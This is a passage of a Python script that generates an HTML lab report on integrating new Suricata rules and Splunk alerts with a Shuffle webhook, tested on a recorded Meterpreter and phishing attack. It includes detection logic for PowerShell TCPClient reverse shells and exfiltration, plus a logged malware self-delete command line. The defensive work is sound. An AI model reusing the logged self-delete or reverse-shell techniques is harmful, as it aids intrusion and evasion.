(5,552 alerts) and was tuned to 1 alert before deployment ({C}). Each new Splunk alert returned its row on the attack window and 0 rows on a
clean window ({C}). Splunk sent 8 test alerts to the Shuffle workflow, every one answered with HTTP 200, and Shuffle shows 8 FINISHED runs with
the alert fields in the incident record ({C}). The malware was <b>not</b> run again: all tests use the recorded capture and the logs already
in Splunk ({C}). TheHive is not deployed, so no case is opened; Shuffle's incident record is the end of the chain.</p>""")
    b.append(vt(["Step (4 Dec 2026, Server_SPL clock, PST)", "Result", "Evidence", "Verdict"], [
        ["1 Rules written and read on the server 08:01", "4 rules in Z:\\rules_test\\new_deep_rules.rules", "P-01", "C"],
        ["2 Offline replay, rev 1 08:02&ndash;08:04", "Attack: 4 / 4 / 8 / 5,552 alerts; clean: 0", "P-02", "C"],
        ["3 Tuning, rev 2 08:04&ndash;08:06", "Attack: 4 / 4 / 7&ndash;8 / 1; clean: 0", "P-03", "C"],
        ["4 Deployed to the live sensor 08:12", "Backup, 15 local rules, 53,122 rules loaded, 0 failed, service running", "P-04", "C"],
        ["5 Live-config replay fed to Splunk 08:14", "17 alerts of the new sids &rarr; index=network", "P-05", "C"],
        ["6 Splunk alerts + TEST copies added 08:14&ndash;08:27", "4 alerts + 9 TEST searches; Splunk restarted by hand", "P-06, P-07, P-12", "C"],
        ["7 TEST results 08:25&ndash;08:30", "Attack window 1 row each, clean window 0; Suricata 6 rows", "P-08, P-10", "C"],
        ["8 Webhook to Shuffle 08:25:04&ndash;08:26:06", "8 deliveries, HTTP 200, 8 FINISHED runs", "P-09, P-13&ndash;P-19", "C"],
        ["9 Cleanup 08:31&ndash;08:34", "9 TEST searches disabled; production alerts enabled", "P-11, P-12", "C"],
    ]))
    b.append("<h2>2. How the pipeline works</h2>")
    b.append("""<pre>PC1_V (victim)  Sysmon, Security, PowerShell logs
    --> Splunk Universal Forwarder :9997 --> Splunk index=depi
Server_SPL  Suricata 8.0.8 (local.rules + ET Open) eve.json
    --> Splunk index=network
Splunk app nta_lab: scheduled alerts (every 5 min, last 15 min)
    --> webhook (HTTPS) --> shuffler.io workflow "NTA - Splunk Alert Triage"
        Splunk alert webhook --> Build incident record</pre>""")
    b.append("<p>Every NTA alert outputs the same fields: <code>signature, src_ip, dest_ip, dest_port, mitre, severity, first_seen, last_seen, count, host</code>, "
             "so the Shuffle workflow builds the same incident record for every source. The webhook URL is a secret and is not printed in this report.</p>")

    b.append("<h2 class='pb'>3. Suricata rules</h2>")
    b.append("<pre>" + E(open(os.path.join(X, PX, "new_deep_rules.rules"), encoding="utf-8").read().replace("; ", ";\n    ", 0)) + "</pre>")
    b.append(table(["sid", "What it detects (from the Wireshark report)", "MITRE"], [
        ["9100101", "The Meterpreter reflective-DLL stage: payload starting with MZARUH sent from the attacker", "T1105, T1620"],
        ["9100102", "A gophish-generated mail read over MailHog's HTTP API (X-Mailer: gophish)", "T1566.001"],
        ["9100103", "The PowerShell backup shell retrying :4445 (10 SYNs per minute from one host)", "T1059.001, T1095"],
        ["9100104", "More than 50 MB uploaded by one internal host on a non-web port", "T1041, T1048"],
    ]))
    b.append(shot("P-01_suricata_new_rules_file_on_server.png", "P-01 - The rules file read on Server_SPL from the shared folder (Z:)", 600))
    b.append("<div class='note'>The shared folder (Z:) had dropped off Server_SPL after a restart. It was attached again as a <b>transient</b> "
             "VirtualBox share and mapped with <code>net use Z: \\\\VBOXSVR\\nta</code>; it will drop again on the next VM restart.</div>")

    b.append("<h2>4. Offline test on the recorded captures</h2>")
    b.append("<p><code>srv_deep_replay.ps1</code> ran Suricata in file mode on three captures, once with the default settings and once with the "
             "tuned stream settings used on the sensor (midstream on, 16 MiB reassembly and body limit). The rules were passed with <code>-s</code> "
             "and the output went to a test folder, so the live sensor was not touched.</p>")
    b.append(shot("P-02_suricata_replay_rev1_alerts_per_pcap.png", "P-02 - rev 1: alerts per capture (attack / clean attack day / clean Week 1)", 600))
    b.append(f"""<p>All four rules fired only on the attack capture ({C}). Rule 9100104 raised <b>5,552</b> alerts: <code>stream_size</code> stays
true for every packet after 50 MB, so one exfiltration gave one alert per packet ({C}). Rule 9100103 also logged a warning because it had no
direction. Rev 2 adds <code>threshold: type limit, track by_src, count 1, seconds 600</code> to 9100104 and <code>flow:to_server</code> to
9100103.</p>""")
    b.append(shot("P-03_suricata_replay_rev2_tuned_alerts_per_pcap.png", "P-03 - rev 2: 9100104 down to 1 alert, clean captures still 0, no warning", 600))
    b.append(vt(["sid", "Attack capture (time, PST)", "Clean captures", "Verdict"], [
        ["9100101", "4 alerts at 10:43:11 on the two Meterpreter sessions (:51158, :51159), the stage download", "0", "C"],
        ["9100102", "4 alerts 10:41:57&ndash;10:42:06 from 192.168.1.87:8025 (MailHog) to the victim", "0", "C"],
        ["9100103", "7 (default) / 8 (tuned) alerts 10:43:22&ndash;10:50:52, the :4445 retry loop", "0", "C"],
        ["9100104", "1 alert at 10:47:33 on the :4444 session 51158, 43 s after the upload began at 10:46:50", "0", "C"],
    ]))
    b.append(f"<p>The 7 vs 8 difference for 9100103 comes from the midstream setting; the exact cause was not examined ({N}).</p>")

    b.append("<h2 class='pb'>5. Deployment on the live sensor</h2>")
    b.append(shot("P-04_suricata_live_sensor_rules_applied.png", "P-04 - Backup, 4 rules added, suricata -T passed, service restarted, rules loaded", 600))
    b.append(f"""<p><code>srv_apply_deep_suricata.ps1</code> copied <code>suricata.yaml</code> and <code>local.rules</code> to
<code>C:\\NTA\\backup_deep_20261204_081242</code>, appended the 4 rules (11 &rarr; 15 local rules), ran <code>suricata -T</code> (it would
restore the backup on failure) and restarted the service. The engine loaded 53,122 rules with 0 failed and was running at 08:13:04 ({C}). The two
warnings on screen (missing <code>threshold.config</code>, direction of rule 1000006) were there before this change.</p>""")
    b.append("<h2>6. Feeding the IDS alerts into Splunk</h2>")
    b.append(shot("P-05_suricata_live_config_replay_feed_to_splunk.png", "P-05 - Attack capture replayed through the live configuration; only the new sids passed to Splunk", 600))
    b.append(f"""<p>The attack is over and the malware must not run again, so the live sensor cannot see it. Instead the attack capture was replayed
through the <b>live</b> configuration (live local.rules, no extra rule file). It produced 27 alerts, 17 of them from the new sids. Only those 17 alert
lines were written to <code>C:\\NTA\\suricata-offline\\deep_rules_20261204\\eve.json</code>, a folder Splunk already reads into
<code>index=network</code>. Writing only the alerts avoids duplicating the flow records that are already indexed ({C}). Splunk stamps these
replayed events one hour late (11:41&ndash;11:51 instead of 10:41&ndash;10:51), the known offset of offline EVE files in this lab ({C}).</p>""")

    b.append("<h2 class='pb'>7. Splunk alerts</h2>")
    b.append(table(["Alert (app nta_lab)", "Behaviour", "Logic", "MITRE / severity"], [
        ["NTA - Self-delete after copy (timeout then del, Sysmon EID 1)", "B2", "Process command line matches <i>timeout /t N &hellip; &amp; del</i>", "T1070.004, T1036.005 / high"],
        ["NTA - Exe in Temp started by user-writable parent (Sysmon EID 1)", "B4", "An .exe in AppData\\Local\\Temp started by a parent in AppData or Downloads", "T1204.002, T1036.005 / medium"],
        ["NTA - PowerShell TCPClient reverse shell (Sysmon EID 1)", "B7", "Command line contains Net.Sockets.TCPClient; IP and port taken from it", "T1059.001, T1095 / critical"],
        ["NTA - Burst of process access from unbacked memory (Sysmon EID 10)", "B7b", "CallTrace has UNKNOWN and one process opens &ge;20 other processes", "T1055, T1057 / high"],
    ], raw=True))
    b.append("<p>Each alert runs every 5 minutes over the last 15 minutes, staggered by one minute, with the same webhook action and 30-minute "
             "suppression as the existing NTA alerts. The settings (except search and schedule) are copied from the existing Persistence alert, "
             "so the webhook URL is copied without ever being printed. <code>savedsearches.conf</code> was backed up first to "
             "<code>C:\\NTA\\backup_deep_splunk_20261204_081438</code>.</p>")
    b.append("<p><b>How they were tested.</b> For each alert two TEST copies were added. They run every minute over fixed times: the <b>attack "
             "window</b> (3 Dec 10:30&ndash;11:00 PST, webhook on) and a <b>clean window</b> (3 Dec 04:00&ndash;10:30 PST, after the indexes were "
             "emptied at 03:51 and before the attack; webhook off). A ninth TEST searched the replayed IDS alerts. Each TEST ends in "
             "<code>| outputcsv</code>, so the rows can be read from disk on the server without signing in to Splunk Web.</p>")
    b.append(shot("P-06_splunk_alerts_added_restart_error.png", "P-06 - 4 alerts and 9 TEST searches added; Restart-Service timed out while stopping Splunk", 600))
    b.append(shot("P-07_splunk_service_started_after_change.png", "P-07 - Splunkd started by hand and running (08:23:45 start)", 600))
    b.append(f"<p>Restart-Service gave up while Splunk was still stopping. Splunk then stopped, and it was started by hand. No configuration "
             f"error appeared ({C}).</p>")

    b.append("<h2 class='pb'>8. Test results</h2>")
    b.append(shot("P-08_splunk_scheduler_log_test_runs.png", "P-08 - scheduler.log: attack-window TESTs return rows, clean-window TESTs return 0", 600))
    b.append(vt(["Alert", "Attack window", "Clean window", "Verdict"], [
        ["B2 self-delete", "1 row: 2 events 10:42:41.142 &ndash; 10:42:53.186, cmd.exe /c timeout /t 2 /nobreak &gt;nul &amp; del \"&hellip;\\Downloads\\WinRAR_Update_v7.01.exe\"", "0", "C"],
        ["B4 exe in Temp", "1 row: winrar-x64-701.exe started 2 times 10:42:53.182 &ndash; 10:42:56.955 by WinRarUpdate.exe", "0", "C"],
        ["B7 TCPClient shell", "1 row: 4 events 10:42:57.910 &ndash; 10:43:04.137 to 192.168.1.87:4445", "0", "C"],
        ["B7b unbacked burst", "1 row: pid 9624 opened 118 processes in 436 events, 10:46:16.709 &ndash; 10:46:17.132", "0", "C"],
        ["Suricata sid 9100101&ndash;104", "6 rows (the 17 alerts grouped by signature and port)", "&ndash;", "C"],
    ]))
    b.append(shot("P-10_splunk_test_results_outputcsv_rows.png", "P-10 - The rows each TEST returned (outputcsv), read on the server", 600))
    b.append(f"""<p>B7 lists two parents: WinRarUpdate.exe for the two loops (pids 11272 and 9860) and powershell.exe for two more events with
the same text, likely child processes started by the loop command ({I}). Some runs at 08:28:01 and 08:30:06 were <b>skipped</b> by the scheduler.
Nine searches every minute plus the regular alerts went over Splunk's concurrent-search limit ({I}). The next minute's runs succeeded, and the
regular 5-minute alerts are not affected.</p>""")

    b.append("<h2 class='pb'>9. Delivery to Shuffle</h2>")
    b.append(shot("P-09_splunk_webhook_to_shuffle_http200.png", "P-09 - splunkd.log: 8 webhook deliveries, all HTTP 200, exit code 0 (URL masked)", 600))
    b.append(f"""<p>Splunk invoked the webhook 8 times between 08:25:02 and 08:26:04: once each for B7, B4, B7b and B2, and 4 times for the
Suricata TEST. Each call took 1.9&ndash;3.2 s and Shuffle answered HTTP 200 ({C}). The Suricata TEST had 6 rows but sent 4 alerts. The
suppression settings copied from the template merged rows with the same signature ({I}). Later runs were suppressed for 30 minutes as designed
(<code>suppressed=1</code> in P-08).</p>""")
    b.append(shot("P-17_shuffle_run_debugger_host_browser_8_runs.png", "P-17 - Shuffle Workflow Run Debugger (host browser): 8 FINISHED runs 16:25:04-16:26:06 UTC = 08:25:04-08:26:06 PST", 600))
    b.append(shot("P-13_shuffle_workflow_runs_from_test.png", "P-13 - The same runs in the workflow's run list (Edge on Server_SPL, server time)", 600))
    b.append(shot("P-14_shuffle_run_B2_payload_top.png", "P-14 - B2 run: FINISHED, search_name 'NTA TEST - B2 [attack window]', host and command", 600))
    b.append(shot("P-15_shuffle_run_B2_incident_record.png", "P-15 - B2 incident record built by Shuffle: signature, severity high, MITRE, first/last seen", 600))
    b.append(shot("P-16_shuffle_run_suricata_9100102_incident_record.png", "P-16 - Suricata run: sid 9100102 gophish, 192.168.1.87 -> 192.168.1.152:51137, severity medium", 600))
    b.append(shot("P-18_shuffle_run_B7b_execution_argument_host_browser.png", "P-18 - B7b run (host browser): execution argument from Splunk", 600))
    b.append(shot("P-19_shuffle_run_B7b_incident_record_host_browser.png", "P-19 - B7b incident record: 118 processes, 436 events, T1055;T1057, severity high", 600))
    b.append("<p>Shuffle's own times are UTC in the debugger (P-17) and the viewer's local time in the run panel (UTC+2 on the host in P-18, PST on "
             "Server_SPL in P-13). All three show the same runs.</p>")

    b.append("<h2 class='pb'>10. Cleanup and final state</h2>")
    b.append(shot("P-11_splunk_test_stanzas_disabled.png", "P-11 - The 9 TEST searches disabled; Splunkd running again", 600))
    b.append(shot("P-12_splunk_all_nta_alerts_table.png", "P-12 - All 27 saved searches in nta_lab: 17 alerts enabled, Pipeline test and 9 TESTs disabled", 600))
    b.append(table(["Behaviour / signal", "Alert(s) sending to Shuffle", "Status"], [
        ["B1 Defender tampering", "NTA - Defender detection or tampering", "existing"],
        ["B2 Self-migration and delete", "NTA - Self-delete after copy; NTA - Suspicious process from user-writable path", "new + existing"],
        ["B3 Encryption, ransom note", "NTA - Ransom note created", "existing"],
        ["B4 Decoy installer", "NTA - Exe in Temp started by user-writable parent", "new"],
        ["B5 Firewall rules", "NTA - Firewall rule added by netsh", "existing"],
        ["B6 Persistence, getsystem", "NTA - Persistence; NTA - getsystem named-pipe service; NTA - lsass access", "existing"],
        ["B7 Backup shell, in-memory Meterpreter", "NTA - PowerShell TCPClient reverse shell; NTA - Burst of process access from unbacked memory; NTA - Hidden or encoded PowerShell", "new + existing"],
        ["Network: stage, phishing, beacon, exfiltration", "NTA - Suricata alert (all sids incl. 9100101-104); C2 4444-4445; Large outbound transfer; Port scan; Threat intel", "existing alert, new rules"],
    ]))
    b.append("<h2>11. Limits and next steps</h2><ol>"
             "<li><b>No live re-run.</b> The alerts were proven on recorded data (capture and indexed logs), not on a new live attack, because the "
             "malware must not be executed again. The regular alerts use the same searches over the last 15 minutes, so in a new attack they would fire within about 5 minutes (Inferred).</li>"
             "<li><b>Live sensor visibility</b> of PC1_V traffic was not re-tested today (Not proven). The sensor listens on Server_SPL's own address; without port mirroring it may not see traffic between the victim and the attacker.</li>"
             "<li><b>False positives.</b> The clean window is 6.5 hours of one victim. Updaters that start a program from Temp (B4) and .NET programs with JIT code (B7b) may trigger in a larger network (Inferred); tune with allow-lists.</li>"
             "<li><b>Delivery reliability.</b> splunkd.log also shows two earlier failures at 01:05 and 01:10 (getaddrinfo failed: no DNS for shuffler.io). Splunk's webhook has no retry, so an alert raised during an outage is lost. A local Shuffle or a retry queue fixes this.</li>"
             "<li><b>Shared folder</b> Z: on Server_SPL is transient; add it as a permanent share in VirtualBox if it is needed after a restart.</li>"
             "<li>TheHive is not deployed; Shuffle's incident record is the end of the chain.</li></ol>")
    b.append("<h2>Appendix - Files</h2>")
    rows = [[f, f"{os.path.getsize(os.path.join(X, PX, f)):,} B"] for f in sorted(os.listdir(os.path.join(X, PX)))]
    b.append(table(["exports/pipeline/", "Size"], rows))
    b.append(table(["Script (shared folder, run on Server_SPL)", "Purpose"], [
        ["srv_deep_replay.ps1", "Offline replay of 3 captures, default + tuned"], ["srv_apply_deep_suricata.ps1", "Backup, add rules, test, restart Suricata"],
        ["srv_deep_e2e_feed.ps1", "Replay through the live config, feed the new alerts to Splunk"], ["srv_splunk_deep.ps1", "Backup, add alerts and TEST searches"],
        ["srv_deep_check.ps1", "Read scheduler.log, webhook log and TEST rows"], ["srv_deep_test_off.ps1", "Disable the TEST searches"],
        ["srv_alert_table.ps1", "List every saved search, its schedule and state"],
    ]))
    doc("detection_pipeline_report.html", "Detection Pipeline Integration Report", "".join(b))

if __name__ == "__main__":
    only = sys.argv[2:] or ["wireshark", "splunk", "containment", "pipeline"]
    for f in only: globals()[f]()
